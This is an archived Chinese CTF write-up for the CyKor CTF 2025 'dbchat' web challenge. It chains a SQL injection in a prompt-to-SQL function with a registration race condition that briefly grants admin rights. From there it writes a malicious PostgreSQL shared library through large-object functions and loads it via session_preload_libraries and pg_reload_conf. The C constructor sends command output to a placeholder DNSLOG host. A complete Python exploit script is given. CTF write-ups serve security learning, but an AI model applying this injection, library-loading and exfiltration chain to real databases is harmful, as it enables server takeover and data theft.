---
title: CyKor CTF 2025 dbchat wp
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/cykor-ctf-2025
published_at: '2025-12-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: '最近事情有点多，上线写了一题就去忙其他的了（ dbchat def _generate_sql(self, prompt: str) -> (str, List): m = self._pattern.match(prompt)
  if not m:'
license: 版权归原作者所有
content_hash: sha256:79c85a53ab35099183cbc108cdee4cd864daa2d3693b66434af565893d9a27e2
---

> **原文标题**：CyKor CTF 2025 dbchat wp
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/cykor-ctf-2025>
> **发布日期**：2025-12-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-12-8*

更新于
*2025-12-
8*

作者
*ENOCH*

*16~21 分钟*
阅读

> 最近事情有点多，上线写了一题就去忙其他的了（

## **dbchat**

```python
    def _generate_sql(self, prompt: str) -> (str, List):
        m = self._pattern.match(prompt)
        if not m:
            return None
        field = m.group("field").lower()
        name = m.group("name").strip()
        if field not in self.ALLOWED_FIELDS:
            return None
        sql = f"SELECT {field} FROM people WHERE name='{name}';"
        return sql
```

这里明显可以sql注入

但是需要admin权限

```python
@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        data = request.get_json() or {}
        username = data.get('username', '')
        pw1 = data.get('password', '')
        pw2 = data.get('confirm_password', '')
        role = data.get('role', '')

        if not username:
            return jsonify(success=False, message='Please enter your ID'), 400
        if load_user(username):
            return jsonify(success=False, message='The ID is already in use'), 400
        if not pw1 or not pw2:
            return jsonify(success=False, message='Please enter your password'), 400
        if pw1 != pw2:
            return jsonify(success=False, message='Password does not match'), 400
        if role == 'admin':
            return jsonify(success=False, message='role can not be admin'), 400

        pw_hash = hash_password(pw1)
        save_user(username, pw_hash)
        msg = get_msg(username)
        rank = get_username_rank(username)
        ROLE.insert(rank, role)
        MSG.insert(rank, msg)
        return jsonify(success=True, message='Registration successful! Please log in.'), 201
```

但这里存在一个条件竞争问题

如果注册一个用户，用户的json会被立刻写进文件，但是此时`ROLE` 列表可能并未更新

```python
def get_username_rank(username):
    username = str(username)
    files = [f for f in os.listdir(USERS_DIR) if f.endswith('.json')]
    files.sort()

    my_file = f"{username}.json"
    if my_file not in files:
        return None

    rank = files.index(my_file)
    return rank
```

这里的`get_username_rank`基于文件系统，如果让rank刚好为原来admin的rank但是`ROLE` 未更新，这时候可以短暂拥有admin权限

然后就是必须getshell才能读取flag

```docker
RUN gcc -o flag flag.c
RUN rm flag.c
RUN chmod 0111 flag
```

考虑写入并加载恶意so

```c
#include "postgres.h"
#include "fmgr.h"
#include <stdlib.h>
#include <unistd.h>

#ifdef PG_MODULE_MAGIC
PG_MODULE_MAGIC;
#endif

void __attribute__((constructor)) init() {
    unsetenv("LD_PRELOAD");

    system("python3 -c \\"import subprocess, urllib.request, urllib.parse; flag = subprocess.check_output('/app/flag').decode().strip(); data = urllib.parse.urlencode({'flag': flag}); urllib.request.urlopen('<http://DNSLOG/?'> + data)\\"");
    system("/app/flag > /app/users/flag");
}
```

这里因为依赖问题，加载so后数据库可能崩溃，所以选择直接将flag发送出去

编译

```bash
gcc -I$(pg_config --includedir-server) -fPIC -shared -o hack.so hack.c
xxd -p hack.so | tr -d '\\n' > hack.hex
```

然后向`/etc/postgresql/17/main/conf.d/`写入配置文件

内容为

```python
session_preload_libraries = '/app/users/hack.so'
```

然后用`pg_reload_conf()`重载配置

搓一个自动化脚本

```python
import requests
import threading
import time

BASE_URL = "<http://localhost:5000>"

ANSWER = "no"

def register_thread(username, password):
    try:
        requests.post(f"{BASE_URL}/register", json={
            "username": username,
            "password": password,
            "confirm_password": password,
            "role": "user"
        })
    except:
        pass

def attack_thread(username, password, paylaod):
    global ANSWER
    s = requests.Session()
    login_url = f"{BASE_URL}/login"
    chat_url = f"{BASE_URL}/admin/chat"
    login_data = {"username": username, "password": password}
    chat_data = {"question": paylaod}

    start_time = time.time()
    while time.time() - start_time < 10:
        if ANSWER != "no":
            return
        try:
            login_resp = s.post(login_url, json=login_data)
            if login_resp.status_code == 200:
                chat_resp = s.post(chat_url, json=chat_data, allow_redirects=False)
                if chat_resp.status_code == 200:
                    try:
                        res_json = chat_resp.json()
                        answer = res_json.get('answer', '')

                        print("ANSWER:  " + answer)
                        ANSWER = answer

                    except:
                        pass
                elif chat_resp.status_code == 302:
                    pass
        except Exception as e:
            pass

def attack(payload,username):
    password = "password123"

    payload = f"what is location of ' UNION ALL SELECT {payload} WHERE '1'='1 ?"

    t_att = threading.Thread(target=attack_thread, args=(username, password, payload))
    t_att.daemon = True
    t_att.start()

    time.sleep(1)

    t_reg = threading.Thread(target=register_thread, args=(username, password))
    t_reg.daemon = True
    t_reg.start()

    t_reg.join()
    t_att.join(timeout=2)

if __name__ == "__main__":
    with open("hack.hex") as f:
        hex = f.read()
    attack(f"lo_from_bytea(0, decode('{hex}', 'hex'))::text", "000")
    if ANSWER == "no":
        print("failed 1")
        exit(1)
    OID = ANSWER
    ANSWER = "no"
    attack(f"lo_export({OID}, '/app/users/hack.so')::text", "001")
    ANSWER = "no"
    attack("lo_from_bytea(0, decode('73657373696f6e5f7072656c6f61645f6c6962726172696573203d20272f6170702f75736572732f6861636b2e736f270a', 'hex'))::text", "002")
    if ANSWER == "no":
        print("failed 3")
        exit(1)
    OID = ANSWER
    ANSWER = "no"
    attack(f"lo_export({OID}, '/etc/postgresql/17/main/conf.d/zzz_hack.conf')::text", "003")
    if ANSWER == "no":
        print("failed 4")
        exit(1)
    ANSWER = "no"
    attack("pg_reload_conf()::text", "004")
    ANSWER = "no"
    attack("pg_read_file('/app/users/flag')::text", "005")
```

然后flag会被发送到DNSLOG平台

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

SECCON CTF 14 Quals](/archives/seccon-ctf-14-quals)
[上一篇

铸剑杯 预选赛 WP](/archives/zjb-2025-pre-wp)
